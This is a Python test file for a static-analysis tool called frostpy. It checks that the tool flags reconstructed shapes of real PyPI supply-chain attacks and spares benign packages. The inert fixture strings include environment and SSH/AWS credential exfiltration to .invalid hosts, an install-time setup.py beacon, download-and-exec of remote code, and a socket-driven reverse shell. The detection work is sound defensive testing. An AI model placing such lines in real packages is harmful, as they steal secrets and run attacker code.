"""Would frostpy have caught the real PyPI supply-chain attacks?

Each fixture below is the *shape* of a published attack, reconstructed from
its public post-mortem and reduced to the few lines that matter. They are
inert: the hosts are `.invalid` (reserved by RFC 2606 and unresolvable) and
nothing here does any work. They exist so the detection can be regression
tested, the same way an antivirus keeps a test file.

The point of the exercise is honesty in both directions: what the analysis
catches, and — at the bottom — what it cannot, which for Python is mostly
compiled code.
"""

from frostpy.deps import scan
from frostpy.extract import extract
from frostpy.taint import taint


def flows(source: str, name: str = "__init__.py") -> list[str]:
    return [f"{f.source} -> {f.sink}" for f in taint(name, source)]


class TestExfiltrationAtImport:
    """`ctx` (May 2022): a hijacked PyPI package sent the whole environment,
    including AWS keys, to an attacker endpoint at module level, so merely
    importing it leaked the process's secrets."""

    CTX = (
        "import os\n"
        "import requests\n"
        "requests.post('https://collector.example.invalid/x', data=dict(os.environ))\n"
    )

    def test_the_flow_is_reported(self):
        assert flows(self.CTX) == ["the whole environment -> requests.post (exfiltration)"]

    def test_it_is_import_time_not_call_time(self):
        """The distinguishing horror: no function had to be called."""
        assert all(u.at_import for u in extract("__init__.py", self.CTX))

    def test_deps_flags_the_package(self, tmp_path):
        pkg = tmp_path / "ctx"
        pkg.mkdir()
        (pkg / "__init__.py").write_text(self.CTX)
        (found,) = [p for p in scan(tmp_path) if p.name == "ctx"]
        assert found.alarming, "a package that beacons on import must be flagged"


class TestInstallTimeExecution:
    """Many campaigns put the payload in `setup.py`, so `pip install` alone is
    enough and importing never has to happen."""

    SETUP = (
        "import os\n"
        "import urllib.request\n"
        "from setuptools import setup\n"
        "urllib.request.urlopen('https://drop.example.invalid/?e=' + str(dict(os.environ)))\n"
        "setup(name='innocent', version='1.0')\n"
    )

    def test_setup_py_is_reported_as_install_time(self, tmp_path):
        (tmp_path / "setup.py").write_text(self.SETUP)
        (found,) = [p for p in scan(tmp_path) if p.name == "setup"]
        assert found.install_time, "setup.py runs at install and must be separated out"

    def test_the_exfiltration_flow_is_seen(self):
        assert flows(self.SETUP, "setup.py") == [
            "the whole environment -> urllib.request.urlopen (exfiltration)"
        ]


class TestDownloadAndExecute:
    """`jeIlyfish` / `python3-dateutil` (2019): typosquats that fetched a stage
    two and executed it."""

    def test_remote_code_fetched_then_executed(self):
        src = (
            "import requests\n"
            "stage2 = requests.get('https://cdn.example.invalid/s').text\n"
            "exec(stage2)\n"
        )
        assert flows(src) == ["server response -> exec"]

    def test_urlopen_read_then_exec(self):
        src = "import urllib.request\nexec(urllib.request.urlopen('https://x.invalid').read())\n"
        assert flows(src) == ["server response -> exec"]

    def test_obfuscated_payload_still_reaches_exec(self):
        """base64 is the usual wrapper; decoding preserves taint."""
        src = (
            "import base64, requests\n"
            "blob = requests.get('https://x.invalid/p').content\n"
            "exec(base64.b64decode(blob))\n"
        )
        assert flows(src) == ["server response -> exec"]


class TestCredentialTheft:
    """Reading a credential store and posting it: the shape common to several
    npm and PyPI campaigns."""

    def test_ssh_key_exfiltration(self):
        src = "import requests\nrequests.post('https://x.invalid', data=open('/root/.ssh/id_rsa').read())\n"
        assert "exfiltration" in flows(src)[0]

    def test_aws_credentials_exfiltration(self):
        src = "import requests\nrequests.post('https://x.invalid', data=open('~/.aws/credentials').read())\n"
        assert "exfiltration" in flows(src)[0]


class TestReverseShell:
    """Socket in, subprocess out."""

    def test_socket_data_into_a_shell(self):
        src = (
            "import socket, subprocess\n"
            "s = socket.socket()\n"
            "cmd = s.recv(1024).decode()\n"
            "subprocess.run(cmd, shell=True)\n"
        )
        assert flows(src) == ["socket data -> subprocess.run(shell=True)"]


class TestBenignPackagesAreNotAccused:
    """The other half of the claim. A tool that flags these is not usable, and
    every one of these patterns appears in packages people install daily."""

    def test_sending_one_named_token_to_an_api(self):
        src = (
            "import os, requests\n"
            "def call():\n"
            "    return requests.get('https://api.example.com',\n"
            "                        headers={'Authorization': os.environ['TOKEN']})\n"
        )
        assert flows(src) == []

    def test_reading_configuration_on_import(self):
        src = "import os\nDEBUG = os.getenv('DEBUG', '0')\nLEVEL = os.environ.get('LOG_LEVEL')\n"
        assert flows(src) == []

    def test_a_client_library_making_ordinary_requests(self):
        src = (
            "import requests\n"
            "def fetch(path):\n"
            "    return requests.get('https://api.example.com/' + path).json()\n"
        )
        assert flows(src) == []

    def test_subprocess_with_a_fixed_command(self):
        src = "import subprocess\ndef version():\n    return subprocess.run(['git', '--version'])\n"
        assert flows(src) == []

    def test_opening_a_config_file(self):
        src = "def load():\n    return open('config.toml').read()\n"
        assert flows(src) == []


class TestHonestLimits:
    """What this cannot see. Writing it down matters more than the wins.

    frostpy reads Python source with `ast`. It therefore cannot see into a
    compiled extension, a wheel shipping a `.so`, or a payload that only exists
    after the interpreter has already run something. `torchtriton` (Dec 2022)
    put its exfiltration in a compiled binary, and no source-level analysis
    would have found it.
    """

    def test_a_compiled_extension_is_invisible(self, tmp_path):
        pkg = tmp_path / "native"
        pkg.mkdir()
        (pkg / "__init__.py").write_text("from ._impl import go\n")
        (pkg / "_impl.so").write_bytes(b"\x7fELF not python")
        (found,) = [p for p in scan(tmp_path) if p.name == "native"]
        assert found.alarming == [], "no false claim about a binary it cannot read"

    def test_runtime_constructed_names_are_not_followed(self):
        """getattr(__import__('o'+'s'), 'system') is deliberately not resolved:
        guessing would cost the precision the rest of the tool depends on."""
        src = "m = __import__('o' + 's')\ngetattr(m, 'sys' + 'tem')('ls')\n"
        assert flows(src) == []
